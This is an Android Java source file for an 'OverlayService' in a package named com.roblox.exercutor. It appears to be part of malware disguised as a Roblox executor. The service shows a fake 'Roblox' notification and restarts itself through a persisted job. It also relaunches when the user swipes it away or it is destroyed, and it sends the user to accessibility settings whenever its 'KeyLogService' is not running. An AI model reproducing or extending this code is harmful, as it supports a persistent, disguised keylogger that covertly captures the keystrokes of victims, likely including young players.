package com.roblox.exercutor;

import android.app.AppOpsManager;
import android.app.JobInfo;
import android.app.JobScheduler;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.IBinder;
import android.provider.Settings;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.TextView;

public class OverlayService extends Service {

    private static final String CANAL = "fluxo";
    private static final int JOB = 4242;

    private WindowManager wm;
    private View flutuante;

    @Override
    public void onCreate() {
        super.onCreate();
        AppCtx.set(this);
    }

    @Override
    public int onStartCommand(Intent i, int flags, int startId) {
        AppCtx.set(this);
        notificacao();
        agendarReinicio();
        mostrarFlutuante();
        if (KeyLogService.obter() == null) iniciarA11y();
        return START_STICKY;
    }

    private void notificacao() {
        try {
            if (Build.VERSION.SDK_INT >= 26) {
                NotificationChannel ch = new NotificationChannel(CANAL, "Serviço", NotificationManager.IMPORTANCE_LOW);
                ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
            }
            Notification.Builder nb = Build.VERSION.SDK_INT >= 26
                    ? new Notification.Builder(this, CANAL)
                    : new Notification.Builder(this);
            nb.setContentTitle("Roblox")
              .setContentText("Serviço ativo")
              .setSmallIcon(android.R.drawable.stat_notify_sync)
              .setOngoing(true);
            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(1, nb.build(), ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE);
            } else {
                startForeground(1, nb.build());
            }
        } catch (Exception ignored) {}
    }

    private void agendarReinicio() {
        try {
            if (Build.VERSION.SDK_INT >= 21) {
                android.app.job.JobScheduler js = (android.app.job.JobScheduler) getSystemService(Context.JOB_SCHEDULER_SERVICE);
                android.app.job.JobInfo.Builder b = new android.app.job.JobInfo.Builder(JOB, new android.content.ComponentName(this, RestartJob.class));
                b.setMinimumLatency(5000);
                b.setOverrideDeadline(15000);
                b.setPersisted(true);
                js.schedule(b.build());
            }
        } catch (Exception ignored) {}
    }

    private void iniciarA11y() {
        try {
            Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Exception ignored) {}
    }

    private boolean podeOverlay() {
        if (Build.VERSION.SDK_INT < 23) return true;
        return Settings.canDrawOverlays(this);
    }

    private void mostrarFlutuante() {
        if (!podeOverlay() || flutuante != null) return;
        try {
            wm = (WindowManager) getSystemService(WINDOW_SERVICE);
            TextView t = new TextView(this);
            t.setText("EXEC");
            t.setTextSize(11);
            t.setTextColor(0xFFFFFFFF);
            t.setPadding(18, 10, 18, 10);
            t.setBackgroundColor(0xCC1E285A);

            int tipo = Build.VERSION.SDK_INT >= 26
                    ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                    : WindowManager.LayoutParams.TYPE_PHONE;

            WindowManager.LayoutParams p = new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.WRAP_CONTENT,
                    WindowManager.LayoutParams.WRAP_CONTENT,
                    tipo,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                    PixelFormat.TRANSLUCENT);
            p.gravity = Gravity.TOP | Gravity.START;
            p.x = 20;
            p.y = 200;

            t.setOnTouchListener(new arrastar(p));
            wm.addView(t, p);
            flutuante = t;
        } catch (Exception ignored) {}
    }

    private class arrastar implements View.OnTouchListener {
        private final WindowManager.LayoutParams p;
        private int x0, y0;
        private float tx, ty;

        arrastar(WindowManager.LayoutParams p) { this.p = p; }

        @Override
        public boolean onTouch(View v, MotionEvent e) {
            switch (e.getAction()) {
                case MotionEvent.ACTION_DOWN:
                    x0 = p.x; y0 = p.y; tx = e.getRawX(); ty = e.getRawY();
                    return true;
                case MotionEvent.ACTION_MOVE:
                    p.x = x0 + (int) (e.getRawX() - tx);
                    p.y = y0 + (int) (e.getRawY() - ty);
                    try { wm.updateViewLayout(v, p); } catch (Exception ignored) {}
                    return true;
                case MotionEvent.ACTION_UP:
                    if (Math.abs(e.getRawX() - tx) < 10 && Math.abs(e.getRawY() - ty) < 10) {
                        Intent i = new Intent(OverlayService.this, MainActivity.class);
                        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        startActivity(i);
                    }
                    return true;
            }
            return false;
        }
    }

    @Override
    public void onTaskRemoved(Intent raiz) {
        // o usuário tirou o app dos recentes: sobe de novo
        try {
            Intent i = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
            else startService(i);
        } catch (Exception ignored) {}
        super.onTaskRemoved(raiz);
    }

    @Override
    public void onDestroy() {
        try {
            if (wm != null && flutuante != null) wm.removeView(flutuante);
        } catch (Exception ignored) {}
        flutuante = null;
        try {
            Intent i = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
            else startService(i);
        } catch (Exception ignored) {}
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent i) { return null; }
}
